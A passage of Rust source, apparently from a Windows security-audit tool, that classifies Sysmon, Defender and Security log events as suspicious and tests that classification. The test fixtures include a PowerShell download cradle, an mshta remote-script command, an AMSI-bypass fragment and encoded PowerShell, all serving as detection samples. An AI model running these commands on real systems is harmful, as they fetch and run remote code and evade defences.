        ("Sysmon", 8) => Some("A program started a thread in another program (a way to inject code into it)"),
        ("Sysmon", 10)
            if u32::from_str_radix(lower("Access").trim_start_matches("0x"), 16).is_ok_and(|a| a & 0x10 != 0) =>
        {
            Some("A program read the memory of lsass, which holds the passwords of the accounts signed in")
        }
        ("Sysmon", 19..=21) => Some("A WMI event subscription was created or changed (a stealthy way to start a program)"),
        ("Sysmon", 25) => Some("A program's code was replaced in memory (process hollowing or herpaderping)"),
        ("Microsoft Defender", 1116 | 1117) => Some("Microsoft Defender found a threat"),
        ("Microsoft Defender", 5001 | 5010 | 5012) => Some("A protection of Microsoft Defender was turned off"),
        ("Microsoft Defender", 5007) if lower("After").contains("\\exclusions\\") => Some("An exclusion was added to Microsoft Defender"),
        ("Microsoft Defender", 5007) if lower("After").contains("disable") && lower("After").ends_with("= 0x1") => {
            Some("A protection of Microsoft Defender was turned off")
        }
        (SECURITY, 4720) => Some("A user account was created"),
        (SECURITY, 4728 | 4732 | 4756) if POWERFUL_GROUPS.iter().any(|g| it.get("Group SID") == Some(g)) => {
            Some("An account was added to a group with power over the PC (administrators, Remote Desktop users...)")
        }
        (SECURITY, 4624) => Some("Someone logged on through Remote Desktop"),
        (SECURITY, 4625) if it.get("Failed logons").and_then(|n| n.parse::<u64>().ok()).is_some_and(|n| n >= MANY_FAILURES) => {
            Some("Many failed logons in one day: someone may be guessing a password")
        }
        ("PowerShell", 4104) => it.get("Concern").and_then(|c| SCRIPT_CONCERNS.iter().find(|x| **x == c).copied()),
        _ => None,
    }
}

/// In a comparison: a new event can deserve a look; events that are gone have aged out of the
/// logs (or a log was cleared, which its own event tells). Failed logons grouped by day change
/// as they come: they deserve a look once they are many.
pub fn classify(c: &mut Change) {
    let now = c.new_item.as_ref().and_then(reason);
    let before = c.old_item.as_ref().and_then(reason);
    match (c.kind, now) {
        (ChangeKind::Added, _) => {
            // Script blocks Windows found suspicious, single failed logons, processes created...
            // are common
            let minor = c.new_item.as_ref().is_some_and(frequent);
            c.noise = now.is_none() && minor;
            if let Some(r) = now {
                c.add_reason(r);
            }
        }
        (ChangeKind::Modified, Some(r)) if before.is_none() => {
            c.noise = false;
            c.add_reason(r);
        }
        _ => c.noise = true,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn event(channel: &str, id: u32, data: &[(&str, &str)]) -> EventRecord {
        EventRecord {
            channel: channel.into(),
            id,
            record_id: 42,
            time: crate::win::filetime_now(),
            data: data.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
            ..Default::default()
        }
    }

    #[test]
    fn events_become_items() {
        let e = event(SYSTEM, 7045, &[("ServiceName", "Updater"), ("ImagePath", r"C:\Users\Bob\AppData\Local\Temp\u.exe"), ("AccountName", "LocalSystem")]);
        let it = item(&e);
        assert!(it.key.contains("Service installed: Updater (System #42)"), "{}", it.key);
        assert_eq!(it.get("Program"), Some(r"C:\Users\Bob\AppData\Local\Temp\u.exe"));
        assert!(reason(&it).is_some());
        let plain = item(&event(SYSTEM, 7045, &[("ServiceName", "Vendor"), ("ImagePath", r"C:\Program Files\Vendor\svc.exe")]));
        assert!(reason(&plain).is_none());
        let psexec = item(&event(SYSTEM, 7045, &[("ServiceName", "x"), ("ImagePath", r"%COMSPEC% /c whoami")]));
        assert!(reason(&psexec).is_some());
        let cleared = item(&event(SECURITY, 1102, &[("SubjectUserName", "bob"), ("SubjectDomainName", "PC")]));
        assert_eq!(cleared.get("By"), Some(r"PC\bob"));
        assert!(reason(&cleared).unwrap().contains("cleared"));
        let admins = item(&event(SECURITY, 4732, &[("MemberSid", "S-1-5-21-1-2-3-1001"), ("TargetUserName", "Administrateurs"), ("TargetSid", "S-1-5-32-544")]));
        assert!(reason(&admins).is_some());
        let users = item(&event(SECURITY, 4732, &[("TargetUserName", "Users"), ("TargetSid", "S-1-5-32-545")]));
        assert!(reason(&users).is_none());
        let excl = item(&event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0")]));
        assert!(reason(&excl).unwrap().contains("exclusion"));
        let other = event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan\ScheduleDay = 0x8")]);
        assert!(!keep(&other));
        let off = item(&event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1")]));
        assert!(reason(&off).unwrap().contains("turned off"));
        let cleared_setup = item(&event(SYSTEM, 104, &[("Channel", "Setup"), ("SubjectUserName", "bob")]));
        assert_eq!(cleared_setup.get("Log"), Some("System"));
        assert!(cleared_setup.key.contains("Event log cleared: Setup (System #42)"), "{}", cleared_setup.key);
        assert!(reason(&cleared_setup).is_some());
        let tool = item(&event(POWERSHELL, 4104, &[("ScriptBlockText", "function Write-Result($Json) { [System.Convert]::ToBase64String($b) }")]));
        assert!(reason(&tool).is_none());
        let cradle = item(&event(POWERSHELL, 4104, &[("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')")]));
        assert_eq!(reason(&cradle), Some(SCRIPT_DOWNLOAD));
        let amsi = format!("{}[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "x".repeat(2000));
        assert_eq!(reason(&item(&event(POWERSHELL, 4104, &[("ScriptBlockText", amsi.as_str())]))), Some(SCRIPT_AMSI));
    }

    #[test]
    fn failed_logons_are_grouped() {
        let mk = |user: &str| event(SECURITY, 4625, &[("TargetUserName", user), ("TargetDomainName", "PC"), ("IpAddress", "10.0.0.9"), ("LogonType", "3")]);
        let mut v: Vec<EventRecord> = (0..12).map(|_| mk("admin")).collect();
        v.push(mk("guest"));
        let refs: Vec<&EventRecord> = v.iter().collect();
        let items = failed_logons(&refs);
        assert_eq!(items.len(), 2);
        let admin = items.iter().find(|i| i.get("Account") == Some(r"PC\admin")).unwrap();
        assert_eq!(admin.get("Failed logons"), Some("12"));
        assert_eq!(admin.get("From"), Some("10.0.0.9"));
        assert!(reason(admin).is_some());
        let guest = items.iter().find(|i| i.get("Account") == Some(r"PC\guest")).unwrap();
        assert!(reason(guest).is_none());
    }

    #[test]
    fn new_kinds_of_events() {
        let process = item(&event(SECURITY, 4688, &[("NewProcessName", r"C:\Windows\System32\mshta.exe"), ("CommandLine", "mshta http://x/a.hta"), ("SubjectUserName", "bob")]));
        assert!(process.key.contains("Process created: C:\\Windows\\System32\\mshta.exe (Security #42)"), "{}", process.key);
        assert_eq!(process.get("Command line"), Some("mshta http://x/a.hta"));
        assert!(reason(&process).is_some());
        let plain = item(&event(SECURITY, 4688, &[("NewProcessName", r"C:\Windows\notepad.exe"), ("CommandLine", "notepad")]));
        assert!(reason(&plain).is_none());
        let mut c = crate::compare::sys_change(&plain, ChangeKind::Added);
        classify(&mut c);
        assert!(c.noise);
        let explicit = item(&event(SECURITY, 4648, &[("TargetUserName", "admin"), ("TargetDomainName", "PC2"), ("TargetServerName", "pc2")]));
        assert_eq!(explicit.get("Account"), Some(r"PC2\admin"));
        assert!(reason(&explicit).is_none());
        let svc = item(&event(SECURITY, 4697, &[("ServiceName", "x"), ("ServiceFileName", r"%COMSPEC% /c echo")]));
        assert!(reason(&svc).is_some());
        let task = item(&event(SECURITY, 4702, &[("TaskName", r"\Updater"), ("TaskContentNew", "<Exec>powershell -enc AAAA</Exec>")]));
        assert!(reason(&task).unwrap().contains("changed"));
        let audit = item(&event(SECURITY, 4719, &[("SubcategoryGuid", "{0CCE922B-69AE-11D9-BED3-505054503030}"), ("AuditPolicyChanges", "%%8448, %%8450")]));
        assert_eq!(audit.get("Changes"), Some("Success removed, Failure removed"));
        assert!(reason(&audit).is_some());
        let added = item(&event(SECURITY, 4719, &[("AuditPolicyChanges", "%%8449")]));
        assert!(reason(&added).is_none());
        assert!(reason(&item(&event(SECURITY, 4724, &[("TargetUserName", "alice")]))).is_some());
        let time = |program: &str, before: &str, after: &str| {
            item(&event(SECURITY, 4616, &[("ProcessName", program), ("PreviousTime", before), ("NewTime", after)]))
        };
        assert!(reason(&time(r"C:\Windows\System32\svchost.exe", "2026-12-19T10:00:00.0Z", "2025-01-01T10:00:00.0Z")).is_none());
        assert!(reason(&time(r"C:\Tools\settime.exe", "2026-12-19T10:00:00.0Z", "2025-01-01T10:00:00.0Z")).is_some());
        assert!(reason(&time(r"C:\Tools\settime.exe", "2026-12-19T10:00:00.0Z", "2026-12-19T10:01:00.0Z")).is_none());
        let start = |service: &str, after: &str| item(&event(SYSTEM, 7040, &[("param1", "x"), ("param2", "auto start"), ("param3", after), ("param4", service)]));
        assert!(reason(&start("WinDefend", "disabled")).is_some());
        assert!(reason(&start("mpssvc", "désactivé")).is_some());
        assert!(reason(&start("BITS", "disabled")).is_none());
        assert!(reason(&start("WinDefend", "demand start")).is_none());
        assert!(frequent(&start("BITS", "demand start")));
    }

    #[test]
    fn sysmon_events() {
        let sys = |id: u32, data: &[(&str, &str)]| item(&event(SYSMON, id, data));
        let p = sys(1, &[("Image", r"C:\Windows\System32\cmd.exe"), ("CommandLine", "cmd /c wscript x.vbs"), ("User", r"PC\bob")]);
        assert_eq!(p.get("Log"), Some("Sysmon"));
        assert_eq!(p.get("By"), Some(r"PC\bob"));
        assert!(reason(&p).is_some());
        assert!(reason(&sys(3, &[("Image", r"C:\x.exe"), ("DestinationIp", "1.2.3.4")])).is_none());
        assert!(frequent(&sys(3, &[])));
        assert!(reason(&sys(6, &[("ImageLoaded", r"C:\x.sys"), ("Signed", "false")])).is_some());
        assert!(reason(&sys(6, &[("ImageLoaded", r"C:\x.sys"), ("Signed", "true")])).is_none());
        assert!(reason(&sys(8, &[("SourceImage", r"C:\x.exe"), ("TargetImage", r"C:\Windows\explorer.exe")])).is_some());
        assert!(reason(&sys(10, &[("TargetImage", r"C:\Windows\system32\lsass.exe"), ("GrantedAccess", "0x1010")])).is_some());
        assert!(reason(&sys(10, &[("TargetImage", r"C:\Windows\system32\lsass.exe"), ("GrantedAccess", "0x1000")])).is_none());
        assert!(keep(&event(SYSMON, 10, &[("TargetImage", r"C:\WINDOWS\SYSTEM32\LSASS.EXE")])));
        assert!(!keep(&event(SYSMON, 10, &[("TargetImage", r"C:\Windows\explorer.exe")])));
        let wmi = sys(20, &[("Name", "Updater"), ("Destination", "powershell -enc x")]);
        assert!(wmi.key.contains("WMI event consumer: Updater (Sysmon #42)"), "{}", wmi.key);
        assert!(reason(&wmi).is_some());
        assert!(reason(&sys(25, &[("Image", r"C:\x.exe"), ("Type", "Image is replaced")])).is_some());
    }

    #[test]
    fn share_accesses_are_grouped() {
        let mk = |id: u32, share: &str, ip: &str| event(SECURITY, id, &[("ShareName", share), ("IpAddress", ip), ("SubjectUserName", "bob"), ("SubjectDomainName", "PC")]);
        let v = [mk(5140, r"\\*\C$", "10.0.0.5"), mk(5140, r"\\*\C$", "10.0.0.5"), mk(5140, r"\\*\IPC$", "10.0.0.5"), mk(5145, r"\\*\C$", "::1")];
        let refs: Vec<&EventRecord> = v.iter().collect();
        let items = share_accesses(&refs);
        assert_eq!(items.len(), 3);
        let c = items.iter().find(|i| i.get("Event ID") == Some("5140") && i.get("Share") == Some(r"\\*\C$")).unwrap();
        assert_eq!(c.get("Accesses"), Some("2"));
        assert_eq!(c.get("Account"), Some(r"PC\bob"));
        assert!(reason(c).is_some());
        let ipc = items.iter().find(|i| i.get("Share") == Some(r"\\*\IPC$")).unwrap();
        assert!(reason(ipc).is_none());
        let local = items.iter().find(|i| i.get("Event ID") == Some("5145")).unwrap();
        assert!(reason(local).is_none());
        assert!(grouped(&v[0]) && !grouped(&event(SECURITY, 4688, &[])));
    }

    #[test]
    fn new_kinds_are_left_out_against_older_versions() {
        let ev = |log: &str, id: &str| {
            let mut it = SysItem::new("events", format!("{} {}", log, id));
            it.set("Log", log);
            it.set("Event ID", id);
            it
        };
        let old = vec![ev("System", "7045"), ev("Security", "4625")];
        let new = vec![ev("System", "7045"), ev("Security", "4625"), ev("Security", "4688"), ev("System", "7040"), ev("Sysmon", "1"), ev("Sysmon", "3")];
        let (mut a, mut b) = (old.clone(), new.clone());
        assert!(drop_unrecorded(Version::Release("1.4.0"), &mut a, &mut b).is_some());
        assert_eq!(b, old);
        assert!(drop_unrecorded(Version::Dev("2.5.0"), &mut old.clone(), &mut new.clone()).is_some());
        let (mut a, mut b) = (new.clone(), new.clone());
        assert!(drop_unrecorded(Version::Release("1.5.0"), &mut a, &mut b).is_none());
        assert_eq!(b, new);
    }

    #[test]
    fn times_and_codes() {
        assert_eq!(iso_seconds("1970-01-01T00:00:00Z"), Some(0));
        assert_eq!(iso_seconds("2000-03-01T00:00:01.5Z"), Some(951_868_801));
        assert_eq!(iso_seconds("garbage"), None);
        assert_eq!(audit_changes("%%8449, %%8451"), "Success added, Failure added");
        assert_eq!(audit_changes("-"), "");
    }

    #[test]
    fn new_events_of_this_pc() {
        let started = std::time::Instant::now();
        let items = important_events();
        let mut counts: BTreeMap<(String, String), usize> = BTreeMap::new();
        for i in &items {
            *counts.entry((i.get("Log").unwrap_or("").to_string(), i.get("Event ID").unwrap_or("").to_string())).or_default() += 1;
        }
        println!("Important events: {} items in {:?}", items.len(), started.elapsed());
        for ((log, id), n) in &counts {
            println!("    {} {}: {} items, {} with a point of interest", log, id, n, items.iter().filter(|i| i.get("Log") == Some(log) && i.get("Event ID") == Some(id) && reason(i).is_some()).count());
        }
        for i in items.iter().filter(|i| i.key.ends_with(UNREADABLE)) {
            println!("    not read: {}", i.key);
        }
        if crate::win::is_admin() {
            assert!(!items.iter().any(|i| i.key.ends_with(UNREADABLE) && i.get("Log") == Some(SECURITY)));
        }
    }

    #[test]
    fn unread_logs_are_left_out_of_comparisons() {
        let mut ev = SysItem::new("events", "2026-12-18 10:00:00 · Remote Desktop logon (Security #1)");
        ev.set("Log", "Security");
        let mut unread = SysItem::new("events", format!("Security log {}", UNREADABLE));
        unread.set("Log", "Security");
        let mut sys = SysItem::new("events", "2026-12-18 10:00:00 · Service installed: x (System #2)");
        sys.set("Log", "System");
        let mut a = vec![unread, sys.clone()];
        let mut b = vec![ev, sys];
        assert_eq!(drop_unread(&mut a, &mut b), vec!["Security".to_string()]);
        assert_eq!(a.len(), 1);
        assert_eq!(b.len(), 1);
    }

    #[test]
    fn events_read_back_from_shadow_copies() {
        let day = 24 * 3600 * 10_000_000u64;
        let at = |id: u32, record_id: u64, time: u64, data: &[(&str, &str)]| EventRecord { record_id, time, ..event(SECURITY, id, data) };
        let back = |e: EventRecord, erased: u64, shadow: &str| ReadBack { event: e, erased, shadow: shadow.into() };
        let now = crate::win::filetime_now();
        let (t0, t1, t2) = (now - 3 * day, now - 2 * day, now - day);
        let failure = [("TargetUserName", "bob"), ("TargetDomainName", "PC"), ("IpAddress", "10.0.0.9")];
        // The log was cleared at t1 and t2; shadow copies were made before each
        let backs = vec![
            back(at(4720, 7, t1 + 5, &[("TargetUserName", "evil")]), t2, "2026-12-20 00:15:52"),
            back(at(1102, 1, t1, &[]), t2, "2026-12-20 00:15:52"),
            back(at(4625, 3, t0 + 1, &failure), t1, "2026-12-19 22:43:05"),
            back(at(4625, 4, t0 + 2, &failure), t1, "2026-12-19 22:43:05"),
            back(at(4720, 2, t0, &[("TargetUserName", "eve")]), t1, "2026-12-19 22:43:05"),
        ];
        // The live clearing at t2 tells what it erased, and so does the one at t1, read back
        let live = at(1102, 1, t2, &[]);
        assert_eq!(read_back_note(&live, &backs).as_deref(), Some("2 of the important events it erased, from the shadow copy of 2026-12-20 00:15:52"));
        assert!(read_back_note(&at(1102, 1, t2 + 1, &[]), &backs).is_none());
        assert!(read_back_note(&EventRecord { time: t2, ..event(SYSTEM, 104, &[("Channel", "System")]) }, &backs).is_none());
        let items = read_back_items(&backs);
        assert_eq!(items.len(), 4, "{:?}", items.iter().map(|i| &i.key).collect::<Vec<_>>());
        let clear = items.iter().find(|i| i.get("Event ID") == Some("1102")).unwrap();
        assert_eq!(clear.get(READ_BACK), Some("3 of the important events it erased, from the shadow copy of 2026-12-19 22:43:05"));
        let eve = items.iter().find(|i| i.get("Account").is_some_and(|a| a.contains("eve"))).unwrap();
        let from = eve.get(READ_BACK_FROM).unwrap();
        assert!(from.starts_with("the shadow copy of 2026-12-19 22:43:05 (the Security log was cleared on "), "{}", from);
        assert!(from.ends_with(&format!("{})", crate::win::format_filetime(t1))), "{}", from);
        assert!(reason(eve).is_some());
        // Failed logons grouped apart from those of the live log
        let failures = items.iter().find(|i| i.get("Failed logons").is_some()).unwrap();
        assert!(failures.key.ends_with(" · read back"), "{}", failures.key);
        assert_eq!(failures.get("Failed logons"), Some("2"));
        assert!(failures.get(READ_BACK_FROM).is_some_and(|f| f.starts_with("the shadow copy of 2026-12-19 22:43:05")));
    }

    #[test]
    fn read_back_events_are_left_out_against_older_versions() {
        let mut read_back = SysItem::new("events", "2026-12-19 20:00:00 · Account created: eve (Security #2)");
        read_back.set(READ_BACK_FROM, "the shadow copy of 2026-12-19 22:43:05 (the Security log was cleared on 2026-12-19 23:45:04)");
        let mut cleared = SysItem::new("events", "2026-12-19 23:45:04 · Event log cleared: Security (Security #1)");
        cleared.set(READ_BACK, "1 of the important events it erased, from the shadow copy of 2026-12-19 22:43:05");
        let (a, b) = (vec![cleared.clone()], vec![read_back, cleared]);
        let (mut a2, mut b2) = (a.clone(), b.clone());
        assert!(drop_read_back(Version::Release("1.6.0"), &mut a2, &mut b2).is_none());
        assert_eq!((a2.len(), b2.len()), (1, 2));
        let (mut a, mut b) = (a, b);
        assert!(drop_read_back(Version::Release("1.5.0"), &mut a, &mut b).is_some());
        assert_eq!(b.len(), 1);
        assert!(a[0].get(READ_BACK).is_none() && b[0].get(READ_BACK).is_none());
    }
}
